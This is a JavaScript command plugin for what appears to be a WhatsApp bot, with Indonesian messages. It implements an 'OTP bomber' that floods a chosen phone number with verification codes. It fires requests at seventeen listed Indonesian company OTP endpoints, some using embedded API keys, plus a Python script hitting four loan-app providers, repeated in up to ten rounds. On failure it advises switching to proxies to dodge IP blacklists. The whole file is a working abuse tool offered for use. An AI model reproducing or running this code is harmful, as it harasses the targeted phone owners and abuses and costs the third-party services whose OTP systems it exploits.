import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
var _child_process = await import('node:child_process');
var _util = await import('node:util');
var axios = (await import('axios')).default;

var execFile = _child_process.execFile;
var execPromise = _util.promisify(execFile);
var sleep = function(ms) { return new Promise(function(r) { setTimeout(r, ms); }); };

switch (String(command || '').toLowerCase()) {
case 'otpbombv2': {

  var args = String(q || '').trim().split(/\\s+/);
  var rawPhone = args[0] ? args[0].replace(/[^0-9]/g, '') : null;
  var loopCount = Math.min(parseInt(args[1]) || 1, 10);

  if (!rawPhone || rawPhone.length < 9) {
    await Reply('❌ Format salah.\\nContoh: ' + prefix + 'otpbombv2 628xxxxxxxxx 3');
    return true;
  }

  // Normalisasi nomor
  var p62 = rawPhone;
  if (p62.startsWith('0')) p62 = '62' + p62.slice(1);
  if (!p62.startsWith('62')) p62 = '62' + p62;
  var p08 = '0' + p62.slice(2);

  var ua = 'Mozilla/5.0 (Linux; Android 12; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36';

  await Reply('🚀 *OTP BOMBER V2*\\n\\n🎯 Target: ' + p62 + '\\n🔄 Putaran: ' + loopCount + 'x\\n\\n_Sedang memproses..._');

  (async function() {
    var totalSuccess = 0;
    var totalFailed = 0;
    var pyLogs = [];

    var endpoints = [
      { url: 'https://matahari-backend-prod.matahari.com/api/auth/re-activation',
        data: { mobileCountryCode: '', mobileNumber: p08, activationCode: '' } },
      { url: 'https://internetrakyat.id/api/app/auth/send-otp-register',
        data: { phone_number: p08 }, headers: { 'x-api-key': '280999!FTTH' } },
      { url: 'https://www.bonusbelanja.com/api/auth/registration/app',
        data: { phone: p62, name: 'user', agreeTnc: true, agreeContact: false } },
      { url: 'https://www.alodokter.com/resend-otp',
        data: { user: { phone: p08, uuid: 'f6bd0911---b189-' }, request_via: 'whatsapp' } },
      { url: 'https://api.dokterin.id/user/v1/users/login',
        data: { phone: p62, tnc_accept: true } },
      { url: 'https://api.maulagi.id/api/v2/auth/check',
        data: { credentials: p08 }, headers: { 'X-ML-KEY': 'D09ACCPN9' } },
      { url: 'https://cms.bunda.co.id/api/v1/auth/send-otp',
        data: { phone_number: p62.replace('62',''), country_code: '62', type: 'auth' } },
      { url: 'https://api.fastwork.id/auth/v2/signup.sendVerificationCode',
        data: { phone_number: p08 } },
      { url: 'https://register.paper.id/api/v1/auth/register/send-otp',
        data: { phone: p62, method: 'whatsapp', registered_by: 'web' } },
      { url: 'https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/verification/request-otp',
        data: { accountType: 'customers', applicationType: 'Pinhome Web', countryCode: '62',
                medium: 'whatsapp', otpType: 'register', phoneNumber: p62.replace('62','') } },
      { url: 'https://www.beautyhaul.com/ajax/account/send_otp',
        data: { method: 'WhatsApp', phone: p62 } },
      { url: 'https://account.bliblitiket.com/gateway/gks-unm-go-be/api/v1/otp/generate',
        data: { action: 'REGISTER_OTP', channel: 'WHATS_APP', recipient: p62, recaptchaToken: '' } },
      { url: 'https://www.rumah123.com/api/otp/request-otp',
        data: { ipAddress: '36.67.110.51', phoneNumber: p62, portalId: 1,
                type: 'WHATSAPP', url: 'https://www.rumah123.com/user/login' },
        headers: { 'Base-Url-Core': 'https://www.rumah123.com' } },
      { url: 'https://beta.api.saturdays.com/api/v1/user/otp/send',
        data: { number: p62.replace('62',''), country_code: '+62', type: '' },
        headers: { 'x-api-key': 'GCMUDiuY5a7WvyUNt9n3QztToSHzK7Uj', 'country-code': 'ID' } },
      { url: 'https://gateway.gritero.com/v1/auth/registration/whatsapp/send-otp?langcode=id',
        data: { nama_lengkap: 'User', telepon: p08, email: 'user@mail.com' },
        headers: { 'Xid': '1080504480', 'source': 'ocistok' } },
      { url: 'https://prod.adiraku.co.id/ms-auth/auth/generate-otp-vdata',
        data: { mobileNumber: p62.replace('62',''), type: 'prospect-create', channel: 'whatsapp' } },
      { url: 'https://api.sicepatconsumer.com/v3/masterdata/user/otp/request/' + p62 + '?sms=false',
        method: 'GET', headers: { 'x-recaptcha': 'acf49209:' } }
    ];

    for (var i = 0; i < loopCount; i++) {

      // --- Axios concurrent ---
      var settled = await Promise.allSettled(endpoints.map(function(ep) {
        var cfg = {
          headers: Object.assign(
            { 'Content-Type': 'application/json', 'User-Agent': ua },
            ep.headers || {}
          ),
          timeout: 12000
        };
        return ep.method === 'GET'
          ? axios.get(ep.url, cfg)
          : axios.post(ep.url, ep.data, cfg);
      }));
      var ok = settled.filter(function(r){ return r.status === 'fulfilled'; }).length;
      totalSuccess += ok;
      totalFailed  += (settled.length - ok);

      // --- Python provider ---
      try {
        var pyOut = await execPromise(
          'python3',
          ['./library/SpamOtp.py', p62],
          { timeout: 120000 }  // 120s — cukup untuk 4 provider + auto-install jika perlu
        );
        var stdout = pyOut.stdout || '';
        var stderr = pyOut.stderr || '';

        var providers = ['[KrediOne]','[RupiahCepat]','[Indosaku]','[KreditNavigator]'];
        providers.forEach(function(pv) {
          var label = pv.replace(/[\\[\\]]/g, '');
          var hit = stdout.split('\\n').find(function(l){ return l.includes(pv); });
          if (hit && hit.includes('SUCCESS')) {
            totalSuccess++;
            pyLogs.push('✅ ' + label);
          } else {
            totalFailed++;
            // Kalau ada stderr, tampilkan sebagian untuk debug
            var errHint = stderr ? ' (' + stderr.replace(/\\n/g,' ').slice(0, 80) + ')' : '';
            pyLogs.push('❌ ' + label + errHint);
          }
        });

      } catch(pyErr) {
        totalFailed += 4;
        // Ambil pesan error yang lebih informatif
        var errMsg = '';
        if (pyErr.stderr) {
          // Ambil baris terakhir stderr yang bermakna
          var stderrLines = pyErr.stderr.split('\\n').filter(function(l){ return l.trim(); });
          errMsg = stderrLines[stderrLines.length - 1] || '';
        }
        if (!errMsg && pyErr.message) {
          errMsg = pyErr.message.replace('Command failed: python3 ./library/SpamOtp.py ' + p62, '').trim();
        }
        errMsg = errMsg.slice(0, 100);
        pyLogs.push('❌ Python Error: ' + (errMsg || 'unknown — cek pip install requests cryptography'));
        console.error('[OTPBOMBV2] Python stderr:', pyErr.stderr || pyErr.message);
      }

      if (i < loopCount - 1) await sleep(62000);
    }

    var totalReq = (endpoints.length + 4) * loopCount;
    var report = '';
    report += '✅ *OTP BOMBER V2 SELESAI*\\n\\n';
    report += '🎯 Target  : ' + p62 + '\\n';
    report += '🔄 Putaran : ' + loopCount + 'x\\n';
    report += '━━━━━━━━━━━━━━━━\\n';
    report += '📊 Total   : ' + totalReq + '\\n';
    report += '✔️ Berhasil: ' + totalSuccess + '\\n';
    report += '❌ Gagal   : ' + totalFailed + '\\n\\n';
    report += '*Provider Python (putaran terakhir):*\\n';
    var lastPy = pyLogs.slice(-(4 * Math.min(loopCount, 2)));
    lastPy.forEach(function(l){ report += l + '\\n'; });
    if (totalSuccess === 0) {
      report += '\\n⚠️ Semua gagal. Kemungkinan:\\n';
      report += '• IP VPS kena blacklist → pakai proxy\\n';
      report += '• Library Python belum install → jalankan:\\n';
      report += '  pip install requests cryptography';
    }

    await conn.sendMessage(m.chat, { text: report }, { quoted: m });
  })();

  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:otpbombv2',
  commands: ['otpbombv2'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});
